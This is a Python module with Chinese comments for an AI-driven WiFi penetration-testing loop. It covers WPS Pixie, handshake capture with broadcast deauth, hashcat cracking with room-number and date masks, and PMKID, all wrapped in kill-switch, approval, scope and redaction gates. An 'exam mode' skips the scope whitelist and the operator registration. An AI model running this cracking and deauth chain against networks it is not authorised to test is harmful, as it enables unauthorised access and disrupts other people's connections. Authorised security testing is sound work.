#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WiFi AI 自主循环（wifi_auto_loop.py）

人只做两件事：选定目标、批准一次。其余机器自己跑：
  发现 -> 扫描 -> AI 诊断 -> AI 选方法 -> 破解 -> 报告草稿。

依据（不另发明规则）：
  - 共用核心设计：Kill Switch 最高优先；整场批准只活在审检进程
    内存里，别的进程读不到，所以本循环要求操作者在本窗口显式
    登记注册码序号，只在本进程有效，关窗口就失效；审计七类事件
    进哈希链底账，注册码全文、口令原文永不进日志。
  - 攻击循环（attack_loop.py）：绿/黄/红三级；红灯（删除数据、
    拒绝服务、写生产数据库、留持久化后门、范围外目标）禁止执行，
    逐项批准也不行；结果只能由人在真实靶场跑完后回来填，填时
    必须写证据位置。
  - AI 调用（ai_calling.py）：诊断 / 选方法 / 写报告草稿是真问
    模型；模型不可用时诊断有规则兜底（来源标明），选方法与写
    草稿没有兜底——模型不在，方法就不选、草稿就不写。本循环
    选方法失败时不编一个方法：改走固定尝试顺序并如实记一笔。
  - WiFi 薄接入（wifi_integration.py）：会话登记、目标锁定快照、
    动作校验，校验顺序 Kill Switch -> 会话 -> 动作在列表 ->
    快照已锁定 -> 目标在快照内；快照哈希算法与共用核心完全相同。
  - PTES（ptes_kb.py）：本循环的步骤标签——登记/锁定/批准是
    ptes-1-pre 前期沟通；诊断是 ptes-2-intel 情报收集；选方法是
    ptes-3-threat 威胁建模；执行是 ptes-5-exploit 利用；报告是
    ptes-7-report 报告。利用后不做维持访问。
  - WiFi 链（vizcrack/chains.py + nic.py）：执行走仪表盘用的
    同一个 ChainRunner（select 读循环 + DEVNULL stdin + 超时
    杀进程组），同一套命令模板（reaver Pixie、握手捕获 + deauth
    + 转换 + hashcat、PMKID），同一套换信道验证（nic.switch_channel，
    验证不过不盲跑）。本模块不复制链逻辑，只按仪表盘的顺序调它。
  - 新方法（2026-12-01 定向字典之后）：门牌号掩码（字母 + 已知
    门牌号）、日期掩码（3 位字母 + 显式日期表，混合 -a 7）、
    规则攻击（rockyou + best64）。三者都是 hashcat 的子方法，
    仍要先抓握手；rules 约 38 分钟，只在显式开启时跑，永不进
    默认快速通道；WPS -p 永不自动。
  - deauth 后端（Airgorah 式选择，2026-12-02）：aireplay-ng
    默认，mdk4 可选，auto 自动选在场的；mdk4 缺失自动回落
    aireplay-ng，绝不因此断链；多设备 + mdk4 先写 clients
    文件（-b）。握手链的 deauth 仍是广播（为了搅出握手）。
  - 特权方式（polkit 移植，2026-12-02）：privilege.py 只
    给 iw/ip/airodump-ng/aireplay-ng/hcxdumptool/hcxpcapngtool/
    mdk4/reaver 八个工具做 pkexec 包装；默认 root 直跑（现状），
    polkit 模式只在非 root + 策略已装时包装，不可用时记一笔
    后直跑，不因此拒绝；hashcat 不在白名单（用户态跑 GPU）。
  - PMKID 结果（2026-12-02）：抓到/没抓到、证据路径、原因
    显式记进 state['pmkid_result']，report() 原样带出；是否
    出 PMKID 只能由抓包结果证明，绝不靠扫描猜测。

  !!! 人批一次，机器跑全程，但门一道都不少 !!!
  每条链执行前都重新过 check_chain（急停 -> 会话 -> 快照 ->
  目标在快照内）；Kill Switch 锁定时、没有登记序号、没有一次
  批准、目标不在快照内，一律拒绝并记日志，绝不绕过。WPS -p
  永不自动（要已知 PIN，只能人输）；本循环没有 PIN 入口，
  尝试顺序里也没有 wps-pin。PIN / PSK 永不进日志、状态文件、
  证据文件：reaver 输出过红线（redact_reaver_line）再记，
  破解出的 PSK 只活在本进程内存里（self._cracked_psk），
  与仪表盘做法一致。

  !!! 停止 !!!
  一键停止只停本轮循环：先停当前链的子进程（与仪表盘
  _stop_all 同一套杀法：SIGTERM 进程组，5 秒不到再 SIGKILL），
  再在步骤之间停下，不锁 Kill Switch（急停是另一回事，另有
  Kill Switch 页签）。停止后本轮作废，换目标要结束会话、
  用新码重开一场（快照不可改，wifi_integration 的原规则）。

  !!! 考试模式 !!!
  exam_mode.py 是唯一事实来源（platform-data/exam_mode.json）。
  exam 时只暂停两道门：注册码登记、一次批准（管理员口令）。
  人剩下的门是选目标 + 点开始——点开始即批准（run() 开头的
  _ensure_exam_approval 记一笔，serial 如实写 exam-mode）。
  其余照常：Kill Switch、目标锁定快照、红灯拒绝、WPS -p 永不
  自动、PIN/PSK 永不进日志、一键停止。切回 professional 立即
  恢复全门。考试模式下循环日志里绝不出现编造的注册码序号。
  dry_run=True 时只记计划与校验：每条尝试记一条“演练：未执行，
  未发包”，executed=False，不起子进程。环境变量
  WIFI_AUTO_DRY_RUN=1 让界面以演练模式建循环（只供测试用）。
  链模块不在场且不是演练模式时，执行按失败关闭处理：拒绝，
  不假装跑过。

存放：脚本同目录 platform-data/wifi_auto_loop_state.json（本轮状态）
      platform-data/wifi_auto_loop_log.jsonl（全部决定，哈希链）
      platform-data/evidence/WIFI-AUTO-<run>-<method>.log（每条尝试
      的红线后链输出，证据位置；无 PIN/PSK）

依赖：Python 3 标准库；同目录的 p0_kill_switch.py、
wifi_integration.py、ai_calling.py、attack_loop.py（在场时调用，
缺失时对应检查按失败关闭处理）；平台副本目录的
vizcrack/chains.py、vizcrack/nic.py（在场时执行真链）。

用法：
  python3 wifi_auto_loop.py selftest
"""

from __future__ import annotations

import glob
import hashlib
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import threading
import time
from datetime import date, datetime, timedelta
from pathlib import Path

HERE = Path(__file__).resolve().parent
GENESIS_HASH = "0" * 64
SERIAL_RE = re.compile(r"^\d{8}-\d{4}$")
BSSID_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")
# 考试模式下审计记录里的序号标记（与 exam_mode.EXAM_SERIAL 一致）：
# 不是真序号，只是如实说明“本轮没有注册码序号”。
EXAM_SERIAL = "exam-mode"

# 尝试顺序：WPS Pixie 先（快，不用 PIN），再握手 + hashcat，
# 再 PMKID。WPS -p 永不在此列。
ATTEMPT_ORDER = ("wps", "handshake", "pmkid")
# AI 选的方法映射到循环里的尝试名：scan / report 不是攻击方法，
# hashcat 须先有握手，所以从握手链开始；room_mask / date_mask /
# rules 是 hashcat 的子方法（见 _attempt_room_mask 等）。
METHOD_START = {
    "wps": "wps",
    "room_mask": "room_mask",
    "date_mask": "date_mask",
    "handshake": "handshake",
    "hashcat": "handshake",
    "pmkid": "pmkid",
    "rules": "rules",
}
METHOD_NAMES = {"wps": "WPS Pixie", "handshake": "握手+hashcat",
                "pmkid": "PMKID", "room_mask": "门牌号掩码",
                "date_mask": "日期掩码", "rules": "规则攻击"}
# 8 分钟窗口能试的候选数上限（400 kH/s × 480 秒 ≈ 1.92 亿）。
EIGHT_MIN_BUDGET = 192_000_000
# 规则攻击要的文件（Kali 默认位置；自检可经构造参数覆盖）。
ROCKYOU_PATH = "/usr/share/wordlists/rockyou.txt"
BEST64_PATH = "/usr/share/hashcat/rules/best64.rule"
# hashcat 前缀（与 vizcrack/chains.HASHCAT_CMD 一致）。
HASHCAT_BASE = ["hashcat", "-m", "22000"]
# 红灯动作（与 attack_loop.RED_ACTIONS 一致；模块缺失时用这份硬抄）。
RED_ACTIONS = {"delete_data", "denial_of_service", "write_prod_db",
               "persist_backdoor", "out_of_scope"}
RED_NAMES = {
    "delete_data": "删除数据",
    "denial_of_service": "拒绝服务",
    "write_prod_db": "写生产数据库",
    "persist_backdoor": "在目标上留持久化后门",
    "out_of_scope": "范围外目标",
}
# 步骤与 PTES 阶段（ptes_kb.py）。
STEPS = [
    ("register", "登记会话", "ptes-1-pre", "前期沟通"),
    ("lock", "锁定目标", "ptes-1-pre", "前期沟通"),
    ("approve", "一次批准", "ptes-1-pre", "前期沟通"),
    ("diagnose", "AI 诊断", "ptes-2-intel", "情报收集"),
    ("select_method", "AI 选方法", "ptes-3-threat", "威胁建模"),
    ("execute", "执行破解", "ptes-5-exploit", "利用"),
    ("report", "报告草稿", "ptes-7-report", "报告"),
]
STEP_BY_NAME = {s[0]: s for s in STEPS}
# 链超时（秒，与仪表盘 _run_wps/_run_handshake/_run_pmkid 一致）。
TIMEOUT_WPS = 900
TIMEOUT_CAPTURE = 45
TIMEOUT_DEAUTH = 30
TIMEOUT_CAPTURE2 = 30
TIMEOUT_CONVERT = 60
TIMEOUT_HASHCAT = 1800
TIMEOUT_PMKID_CAPTURE = 120
MIN_FREE_VRAM_MIB = 2048
# hashcat 跑 GPU 前要空出的显存（MiB）。教训 2026-12-01 真机首跑：
# 握手抓全了（M1-M4，.hc22000 已写），hashcat 却 rc=255，
# cuCtxCreate(): out of memory——12GB 卡上 Ollama local 占约
# 10GB，Strata 又占 10708 MiB，hashcat 一个设备都起不来。
# 所以跑 hashcat 前先停模型服务（ollama stop local + 停
# strata-host），再查 nvidia-smi 空闲显存；不够就不跑，
# 不让它白白 rc=255。Ollama 停的只是模型，下次调 /api/chat
# 时自动重载，不用重起服务；Strata 被停了要手工重起。


class WifiAutoLoopError(Exception):
    """自主循环拒绝操作。message 可直接显示给操作者。"""


def now_iso() -> str:
    return datetime.now().astimezone().isoformat(timespec="seconds")


def _canonical(obj: dict) -> bytes:
    return json.dumps(obj, ensure_ascii=False, sort_keys=True,
                      separators=(",", ":")).encode("utf-8")


def _record_hash(prev_hash: str, record: dict) -> str:
    body = {k: v for k, v in record.items() if k != "record_hash"}
    return hashlib.sha256(
        (prev_hash + "|").encode("utf-8") + _canonical(body)).hexdigest()


def _read_jsonl(path: Path) -> list[dict]:
    if not path.exists():
        return []
    return [json.loads(l) for l in path.read_text(encoding="utf-8").splitlines()
            if l.strip()]


def normalize_bssid(value: str) -> str:
    bssid = (value or "").strip().upper()
    if not BSSID_RE.match(bssid):
        raise WifiAutoLoopError(
            f"BSSID 格式不对：{value!r}，应为 AA:BB:CC:DD:EE:FF。")
    return bssid


def _parse_date_hint(hint: str) -> tuple[int, int] | None:
    """日期线索 -> (起年, 止年)。接受 '2023' 或 '2000-2009'，其余无效。"""
    hint = (hint or "").strip()
    m = re.fullmatch(r"(\d{4})", hint)
    if m:
        y = int(m.group(1))
        return (y, y)
    m = re.fullmatch(r"(\d{4})-(\d{4})", hint)
    if m:
        a, b = int(m.group(1)), int(m.group(2))
        if a <= b:
            return (a, b)
    return None


def _date_list(start_year: int, end_year: int) -> list[str]:
    """起止年份内全部有效日期（YYMMDD）。只含真实存在的日子，
    不用 ?d×6（约 97% 是不存在的日期，白白烧掉算力）。"""
    out: list[str] = []
    d = date(start_year, 1, 1)
    end = date(end_year, 12, 31)
    while d <= end:
        out.append(d.strftime("%y%m%d"))
        d += timedelta(days=1)
    return out


def _load_module(name: str, filename: str, extra_dirs: tuple[Path, ...] = ()):
    """按顺序找模块文件：传入的目录 -> 本文件同目录 -> 工作区同名子目录。

    顺序教训 2026-12-01：原来是本文件同目录在先，自检在 Kali 上
    跑时，同目录的真模块（p0_kill_switch.py / ai_calling.py）抢
    在了自检假模块前面——真 Kill Switch 当时未锁定、真 Ollama
    活着，于是“急停锁定应拒”“模型不可用应兜底”4 项全 FAIL，
    而同一份自检在 VM 里（同目录没有真模块）是 45/45。
    自检只传 extra_dirs，生产调用 extra_dirs 为空，所以调换
    顺序不影响生产，只让自检真正隔离。"""
    candidates = []
    for d in extra_dirs:
        d = Path(d)
        candidates.append(d / filename if d.is_dir() else d)
    candidates.append(HERE / filename)
    candidates += [HERE.parent / "p0-kill-switch" / filename,
                   HERE.parent / "ai-calling" / filename,
                   HERE.parent / "wifi-integration" / filename,
                   HERE.parent / "attack-loop" / filename,
                   HERE.parent / "exam-mode" / filename,
                   HERE.parent / "shared-core-step5-audit-ledger" / filename,
                   HERE.parent / "methodology-ptes" / filename]
    for path in candidates:
        if path.exists():
            try:
                spec = importlib.util.spec_from_file_location(name, path)
                module = importlib.util.module_from_spec(spec)
                sys.modules.setdefault(name, module)
                spec.loader.exec_module(module)
                return module
            except Exception:
                continue
    return None


def _load_viz_module(name: str, filename: str,
                     platform_dir: Path | None) -> object | None:
    """从平台副本 vizcrack/ 目录直载一个模块文件（chains.py / nic.py）。

    两个文件只用标准库，没有包内相对导入，可以按单文件直载，
    不必拼 vizcrack 包。平台目录用 wifi_integration 的查找顺序
    （本地副本 -> 环境变量 -> 旧位置）。"""
    dirs: list[Path] = []
    if platform_dir is not None:
        dirs.append(Path(platform_dir))
    env = os.environ.get("VIZ_PLATFORM_DIR")
    if env:
        dirs.append(Path(env).expanduser())
    dirs.append(Path("/media/data/aitools/visual-cracking-platform-v04-13"))
    dirs.append(HERE / "visual-cracking-platform-v04-13")
    for base in dirs:
        path = base / "vizcrack" / filename
        if path.exists():
            try:
                spec = importlib.util.spec_from_file_location(name, path)
                module = importlib.util.module_from_spec(spec)
                sys.modules.setdefault(name, module)
                spec.loader.exec_module(module)
                return module
            except Exception:
                continue
    return None


def _newest_cap(prefix: str) -> str | None:
    """与仪表盘 newest_cap 同规则：同前缀 -0N.cap 里最新的一个。"""
    cands = glob.glob(prefix + "-0*.cap")
    if not cands:
        return None
    return max(cands, key=lambda p: os.path.getmtime(p))


def _remove_stale_file(path: str) -> None:
    """删掉上一轮的残留输出文件：旧文件绝不能冒充本轮结果。"""
    try:
        if os.path.exists(path):
            os.remove(path)
    except OSError:
        pass
class WifiAutoLoop:
    """WiFi AI 自主循环：一轮一个目标，人选定、人批一次，机器跑完。

    runner_factory / task_sink / parallel / scope_check 只供界面
    与自检注入：runner_factory 造 ChainRunner（默认用平台副本的
    真 ChainRunner）；task_sink 是仪表盘的 TaskStore（任务进同一
    个任务队列，不另建）；parallel 是仪表盘的 ParallelRunner
    （一键停止连机器的链一起杀）；scope_check 是仪表盘的
    Scope.check（第二道范围门）。缺省时对应功能降级为“没有”，
    不假装有。
    """

    def __init__(self, data_dir: Path | None = None, *,
                 platform_dir: str | Path | None = None,
                 module_dirs: tuple[Path, ...] = (),
                 dry_run: bool = False,
                 runner_factory=None, task_sink=None, parallel=None,
                 scope_check=None,
                 ai_obj=None, wifi_obj=None,
                 chains_mod=None, nic_mod=None,
                 rules_enabled: bool = False,
                 rockyou_path: str | None = None,
                 best64_path: str | None = None,
                 deauth_backend: str = "aireplay-ng",
                 privilege: str = "root") -> None:
        self.dir = Path(data_dir) if data_dir else HERE / "platform-data"
        self.state_path = self.dir / "wifi_auto_loop_state.json"
        self.log_path = self.dir / "wifi_auto_loop_log.jsonl"
        self.evidence_dir = self.dir / "evidence"
        self._platform_dir = (Path(platform_dir) if platform_dir else None)
        self._module_dirs = module_dirs
        self.dry_run = bool(dry_run)
        self._runner_factory = runner_factory
        self._task_sink = task_sink
        self._parallel = parallel
        self._scope_check = scope_check
        self._ai_obj = ai_obj
        self._wifi_obj = wifi_obj
        self._chains_mod = chains_mod
        self._nic_mod = nic_mod
        # rules 约 38 分钟，超 8 分钟窗口，默认不进快速通道；显式
        # 开启才进（构造参数 rules_enabled，或环境变量 WIFI_AUTO_RULES=1）。
        self._rules_enabled = bool(rules_enabled) or \
            os.environ.get("WIFI_AUTO_RULES") == "1"
        self._rockyou_path = rockyou_path or ROCKYOU_PATH
        self._best64_path = best64_path or BEST64_PATH
        # deauth 后端（Airgorah 式选择）：aireplay-ng 默认 / mdk4 /
        # auto；构造参数 deauth_backend，或环境变量 WIFI_AUTO_DEAUTH。
        self._deauth_backend = (os.environ.get("WIFI_AUTO_DEAUTH")
                                or deauth_backend or "aireplay-ng")
        # 特权方式：root（现状默认）/ polkit；构造参数 privilege，
        # 或环境变量 WIFI_AUTO_PRIVILEGE。polkit 模式只在非 root +
        # 策略已装时包装命令，不可用时记一笔后直跑（见 _priv_cmd）。
        self._privilege_mode = (os.environ.get("WIFI_AUTO_PRIVILEGE")
                                or privilege or "root")
        self._priv_note_logged = False
        self._privilege_mod = None
        self._kill_switch_mod = None
        self._attack_mod = None
        self._exam_mod = None  # exam_mode 模块（只缓存模块，不缓存模式）
        self._run_id = f"{int(time.time())}"
        self._session: dict | None = None
        self._stop = threading.Event()
        self._runner = None  # 当前在跑的 ChainRunner（停止时杀它）
        self._runner_lock = threading.Lock()
        self._cracked_psk: str | None = None  # 只活内存，永不落盘
        self.state: dict = self._load_state()

    # -- 模块加载 ---------------------------------------------------------
    def _exam_module(self):
        if self._exam_mod is None:
            self._exam_mod = _load_module(
                "exam_mode", "exam_mode.py", self._module_dirs)
        return self._exam_mod

    def _exam_mode_now(self) -> bool:
        """当前是不是考试模式：旗标每次现读，不缓存模式本身
        （用户可能在界面另一页签刚切过模式）。模块不在场时
        按 professional 处理（全门，失败关闭）。"""
        mod = self._exam_module()
        if mod is None:
            return False
        try:
            return bool(mod.is_exam_mode(self.dir))
        except Exception:
            return False

    def _mode_str(self) -> str:
        return "exam" if self._exam_mode_now() else "professional"

    def set_deauth_backend(self, backend: str) -> str:
        """界面在开始前可改 deauth 后端（构造后也生效，下一轮用）。"""
        if (backend or "").strip() not in ("aireplay-ng", "mdk4", "auto"):
            raise WifiAutoLoopError(f"未知 deauth 后端：{backend}")
        self._deauth_backend = backend.strip()
        return self._deauth_backend

    def set_privilege(self, mode: str) -> str:
        """界面在开始前可改特权方式（构造后也生效，下一轮用）。"""
        if (mode or "").strip() not in ("root", "polkit"):
            raise WifiAutoLoopError(f"未知特权方式：{mode}")
        self._privilege_mode = mode.strip()
        return self._privilege_mode

    def _privilege(self):
        if self._privilege_mod is None:
            self._privilege_mod = _load_module(
                "privilege", "privilege.py", self._module_dirs)
        return self._privilege_mod

    def _priv_cmd(self, cmd: list[str]) -> list[str]:
        """特权命令包装。root 运行时 pkexec 没有意义，直接跑；
        polkit 模式 + 非 root + 策略可用时走 pkexec；策略不可
        用时记一笔后直跑（polkit 是新增路径，演示前不动 root
        跑法）。白名单外的命令由 privilege 模块拒绝，不直跑。
        hashcat / hcxpcapngtool 不走这里（用户态直接跑）。"""
        if self._privilege_mode != "polkit" or os.geteuid() == 0:
            return cmd
        mod = self._privilege()
        if mod is None:
            return cmd
        wrapped = mod.wrap_command(cmd)
        if wrapped is None:
            if not self._priv_note_logged:
                self._append_log("privilege_fallback",
                                 reason="polkit 不可用（未装 pkexec/策略），"
                                        "特权命令按当前用户直跑")
                self._priv_note_logged = True
            return cmd
        return wrapped

    def _deauth_commands(self, stations: list[str] | None = None
                         ) -> tuple[list[list[str]], str, str]:
        """握手链的 deauth：按配置的后端，mdk4 缺失自动回落。
        返回 (命令列表, 实际后端, 说明)。多设备 + mdk4 时先把
        MAC 写进证据目录的 clients 文件（-b）。旧版 chains.py
        没有后端选择时沿用 aireplay 广播，不炸。"""
        chains = self._chains()
        target = self._require_locked_target()
        resolve = getattr(chains, "resolve_deauth_backend", None)
        if resolve is None:
            return ([chains.deauth_command(target["bssid"],
                                          iface="wlan1mon")],
                    "aireplay-ng", "旧版 chains：无后端选择，用 aireplay-ng")
        backend, note = resolve(self._deauth_backend)
        clients_file = None
        sts = [s for s in (stations or []) if s]
        if backend == "mdk4" and len(sts) > 1:
            clients_file = str(
                self.evidence_dir /
                f"WIFI-AUTO-{self._run_id}-deauth-clients.txt")
            chains.write_deauth_clients_file(sts, clients_file)
        cmds = chains.deauth_commands(
            backend, target["bssid"], str(target["channel"]),
            stations=sts or None, clients_file=clients_file,
            iface="wlan1mon")
        return cmds, backend, note

    def _kill_switch(self):
        if self._kill_switch_mod is None:
            self._kill_switch_mod = _load_module(
                "p0_kill_switch", "p0_kill_switch.py", self._module_dirs)
        return self._kill_switch_mod

    def _attack(self):
        if self._attack_mod is None:
            self._attack_mod = _load_module(
                "attack_loop", "attack_loop.py", self._module_dirs)
        return self._attack_mod

    def _red_actions(self) -> set[str]:
        mod = self._attack()
        if mod is not None and hasattr(mod, "RED_ACTIONS"):
            return set(mod.RED_ACTIONS)
        return set(RED_ACTIONS)

    def _ai(self):
        if self._ai_obj is None:
            mod = _load_module("ai_calling", "ai_calling.py",
                               self._module_dirs)
            if mod is None:
                raise WifiAutoLoopError(
                    "同目录没有 ai_calling.py，AI 诊断/选方法做不了，"
                    "按失败关闭处理。")
            self._ai_obj = mod.AICalling(self.dir,
                                         module_dirs=self._module_dirs)
        return self._ai_obj

    def _wifi(self):
        if self._wifi_obj is None:
            mod = _load_module("wifi_integration", "wifi_integration.py",
                               self._module_dirs)
            if mod is None:
                raise WifiAutoLoopError(
                    "同目录没有 wifi_integration.py，目标锁定/动作校验"
                    "做不了，按失败关闭处理。")
            self._wifi_obj = mod.WifiIntegration(
                self.dir, platform_dir=self._platform_dir,
                module_dirs=self._module_dirs)
        return self._wifi_obj

    def _chains(self):
        if self._chains_mod is None:
            self._chains_mod = _load_viz_module(
                "viz_chains", "chains.py", self._platform_dir)
        return self._chains_mod

    def _nic(self):
        if self._nic_mod is None:
            self._nic_mod = _load_viz_module(
                "viz_nic", "nic.py", self._platform_dir)
        return self._nic_mod

    # -- 状态与日志 ---------------------------------------------------------
    def _load_state(self) -> dict:
        if not self.state_path.exists():
            return self._fresh_state()
        try:
            data = json.loads(self.state_path.read_text(encoding="utf-8"))
        except Exception:
            return self._fresh_state()
        return data if isinstance(data, dict) and "step" in data \
            else self._fresh_state()

    def _fresh_state(self) -> dict:
        return {"run_id": self._run_id, "step": "idle", "status": "未开始",
                "serial": "", "target": None, "snapshot_hash": "",
                "approved": None, "method": "", "attempts": [],
                "findings": [], "excluded": [], "report": None}

    def _save_state(self) -> None:
        self.dir.mkdir(parents=True, exist_ok=True)
        tmp = self.state_path.with_suffix(".tmp")
        tmp.write_text(json.dumps(self.state, ensure_ascii=False, indent=2),
                       encoding="utf-8")
        tmp.replace(self.state_path)

    def _append_log(self, event: str, **fields) -> dict:
        records = _read_jsonl(self.log_path)
        prev = records[-1]["record_hash"] if records else GENESIS_HASH
        record = {"seq": len(records) + 1, "prev_hash": prev,
                  "event": event, "time": now_iso(),
                  "run_id": self._run_id, **fields}
        record["record_hash"] = _record_hash(prev, record)
        self.dir.mkdir(parents=True, exist_ok=True)
        with open(self.log_path, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(record, ensure_ascii=False, sort_keys=True)
                     + "\n")
            fh.flush()
            os.fsync(fh.fileno())
        return record

    def log_records(self) -> list[dict]:
        return _read_jsonl(self.log_path)

    def verify_log(self) -> str | None:
        prev = GENESIS_HASH
        for idx, rec in enumerate(self.log_records(), start=1):
            if rec.get("seq") != idx or rec.get("prev_hash") != prev \
                    or rec.get("record_hash") != _record_hash(prev, rec):
                return f"第 {idx} 条链断。"
            prev = rec["record_hash"]
        return None

    def _set_step(self, name: str, status: str = "") -> None:
        self.state["step"] = name
        if status:
            self.state["status"] = status
        self._save_state()

    # -- 停止 ---------------------------------------------------------------
    def request_stop(self, actor: str = "") -> dict:
        """一键停止本轮：先杀当前链，再在步骤之间停下。不锁急停。"""
        self._stop.set()
        with self._runner_lock:
            runner = self._runner
        if runner is not None:
            try:
                runner.stop()
            except Exception:
                pass
        if self._parallel is not None:
            try:
                self._parallel.stop_all()
            except Exception:
                pass
        self._append_log("stop_requested", actor=actor or "operator",
                         step=self.state.get("step", ""))
        self._set_step(self.state.get("step", ""), "已停止")
        return {"stopped": True, "step": self.state.get("step", "")}

    def stop_requested(self) -> bool:
        return self._stop.is_set()

    # -- 门 -------------------------------------------------------------------
    def _require_not_locked(self) -> None:
        mod = self._kill_switch()
        if mod is None:
            raise WifiAutoLoopError(
                "同目录没有 p0_kill_switch.py，急停状态查不到，"
                "按失败关闭处理：拒绝执行。")
        try:
            mod.KillSwitch(self.dir).require_not_locked()
        except Exception as exc:
            raise WifiAutoLoopError(str(exc)) from exc

    def _require_session(self) -> None:
        # 考试模式：注册码登记已暂停，不要求会话。
        if self._exam_mode_now():
            return
        if not self._session:
            raise WifiAutoLoopError(
                "本次会话没有登记已批准：先登记注册码序号（共用核心"
                "的整场批准只活在审检进程内存里，这里读不到，须由"
                "操作者显式登记）。")

    def _require_locked_target(self) -> dict:
        target = self.state.get("target")
        if not target or not self.state.get("snapshot_hash"):
            raise WifiAutoLoopError("目标未锁定：先选定目标并锁定快照。")
        return target

    def _require_approved(self) -> None:
        if not self.state.get("approved"):
            raise WifiAutoLoopError(
                "本场没有一次批准：先点“一次批准”，批完整场再跑。")

    def _gate_red(self, action_kind: str) -> None:
        """红灯动作在立项处就拒绝，逐项批准也不行。"""
        red = self._red_actions()
        if action_kind in red:
            self._append_log("refuse", action_kind=action_kind,
                             reason=f"红灯动作禁止执行："
                                    f"{RED_NAMES.get(action_kind, action_kind)}")
            raise WifiAutoLoopError(
                f"红灯动作禁止执行：{RED_NAMES.get(action_kind, action_kind)}，"
                "逐项批准也不行。")

    def _check_chain(self, action: str) -> None:
        """每条链执行前重过一次 check_chain；不过即拒绝。"""
        target = self._require_locked_target()
        self._require_not_locked()
        self._require_session()
        wifi = self._wifi()
        ok, reason = wifi.check_chain(action, target["bssid"])
        if not ok:
            raise WifiAutoLoopError(f"动作校验被拒：{reason}")

    # -- 登记 / 锁定 / 批准 -----------------------------------------------------
    def register(self, serial: str, actor: str = "") -> dict:
        if self._exam_mode_now():
            raise WifiAutoLoopError(
                "考试模式已暂停注册码登记：选目标、点开始即批准，"
                "不用登记序号。切回职业模式再登记。")
        serial = (serial or "").strip()
        if not SERIAL_RE.match(serial):
            raise WifiAutoLoopError(
                f"注册码序号格式不对：{serial!r}，应如 20261129-0001。")
        self._session = {"serial": serial, "actor": actor or "operator",
                         "approved_at": now_iso()}
        self.state["serial"] = serial
        self._set_step("register", "已登记会话")
        self._append_log("session_approved", serial=serial,
                         actor=self._session["actor"])
        # 同步给 AI 调用与 WiFi 校验（同一进程内）。
        try:
            self._ai().set_session_approved(serial, actor or "operator")
        except Exception:
            pass
        try:
            self._wifi().set_session_approved(serial, actor or "operator")
        except Exception:
            pass
        return dict(self._session)

    def lock_target(self, bssid: str, ssid: str = "",
                    channel: int | str | None = None,
                    room: str = "", date_hint: str = "") -> dict:
        """人选定一个目标，锁定快照。本轮只动这一个目标。
        room 是目标寝室门牌号（可选，纯数字，用于 room_mask）；
        date_hint 是日期线索（可选，如 2023 或 2000-2009，用于
        date_mask）。两者都只是选方法的事实，不进快照身份，
        所以不传给 wifi_integration，只记在本轮状态里。"""
        exam = self._exam_mode_now()
        self._require_not_locked()
        if exam:
            # 考试模式：没有注册码序号。先给 WiFi 校验层开一个
            # 考试会话（快照哈希用 "exam-mode" 参与计算，仍绑定
            # 目标、仍不可改）；wifi_integration 太旧、没有这个
            # 入口时明确拒绝，不静默降级。
            wifi = self._wifi()
            try:
                wifi.set_exam_mode()
            except AttributeError:
                raise WifiAutoLoopError(
                    "wifi_integration.py 太旧，没有考试模式入口"
                    "（set_exam_mode）：先更新它再用考试模式。")
        else:
            self._require_session()
        if self.state.get("snapshot_hash"):
            if exam and self.state.get("step") in (
                    "done", "stopped", "refused", "idle"):
                # 考试模式：上一轮已结束（或还没跑），换目标即开新一轮，
                # 旧快照作废——循环内存和校验层快照都要清，否则
                # wifi_integration 那边还锁着，锁新目标一样被拒；
                # 职业模式仍按原规则拒绝。
                self._reset_round(keep_target=False)
                wifi = self._wifi()
                try:
                    wifi.reset_snapshot(
                        reason="考试模式换目标，旧快照作废")
                except AttributeError:
                    raise WifiAutoLoopError(
                        "wifi_integration.py 太旧，没有考试模式入口"
                        "（reset_snapshot）：先更新它再用考试模式。")
                self._append_log("relock", mode="exam",
                                 note="考试模式：换目标，旧快照作废")
            else:
                raise WifiAutoLoopError(
                    "本场目标已锁定，快照不可改。换目标要结束会话、"
                    "用新码重开一场。")
        target_bssid = normalize_bssid(bssid)
        try:
            ch = int(channel) if channel not in (None, "") else None
        except (TypeError, ValueError):
            raise WifiAutoLoopError(f"信道不对：{channel!r}。")
        if ch is not None and ch < 1:
            raise WifiAutoLoopError(f"信道不对：{ch}。")
        room = (room or "").strip()
        if room and not room.isdigit():
            raise WifiAutoLoopError(f"门牌号不对：{room!r}，应为纯数字。")
        date_hint = (date_hint or "").strip()
        if date_hint and _parse_date_hint(date_hint) is None:
            raise WifiAutoLoopError(
                f"日期线索不对：{date_hint!r}，应如 2023 或 2000-2009。")
        # 第二道范围门（仪表盘在场时）：Scope 白名单再验一次。
        # 考试模式跳过：考试目标是现场发现的，没法预先列进白名单；
        # 边界只剩锁定快照 + Kill Switch（和仪表盘那两处同一规则）。
        if exam:
            self._append_log(
                "scope_skip", bssid=target_bssid,
                note="考试模式：白名单检查跳过（目标现场发现，"
                     "边界为锁定快照 + Kill Switch）。")
        elif self._scope_check is not None:
            try:
                ok, reason = self._scope_check(ssid.strip(), target_bssid)
            except Exception as exc:
                raise WifiAutoLoopError(
                    f"仪表盘范围校验出错，按失败关闭处理：{exc}") from exc
            if not ok:
                self._append_log("refuse", action="lock",
                                 bssid=target_bssid,
                                 reason=f"仪表盘范围校验被拒：{reason}")
                raise WifiAutoLoopError(f"仪表盘范围校验被拒：{reason}")
        wifi = self._wifi()
        snap = wifi.lock_target(target_bssid, ssid.strip(), ch)
        self.state["target"] = {"bssid": target_bssid,
                                "ssid": ssid.strip(), "channel": ch,
                                "room": room, "date_hint": date_hint}
        self.state["snapshot_hash"] = snap["snapshot_hash"]
        # serial 以快照为准：职业模式是登记的序号，考试模式是
        # "exam-mode" 标记，绝不编序号。
        self.state["serial"] = snap.get("serial", "")
        self._set_step("lock", "目标已锁定")
        self._append_log("lock", serial=self.state["serial"],
                         mode=self._mode_str(),
                         snapshot_hash=snap["snapshot_hash"],
                         bssid=target_bssid, ssid=ssid.strip(),
                         channel=ch, room=room, date_hint=date_hint)
        return snap

    def approve(self, actor: str = "") -> dict:
        """一次批准，管整场。这是本轮唯一的人工门。
        考试模式下没有这一步：点开始即批准，单独调 approve 被拒。"""
        if self._exam_mode_now():
            raise WifiAutoLoopError(
                "考试模式已暂停一次批准：选目标、点开始即批准，"
                "不用单独批准。")
        self._require_not_locked()
        self._require_session()
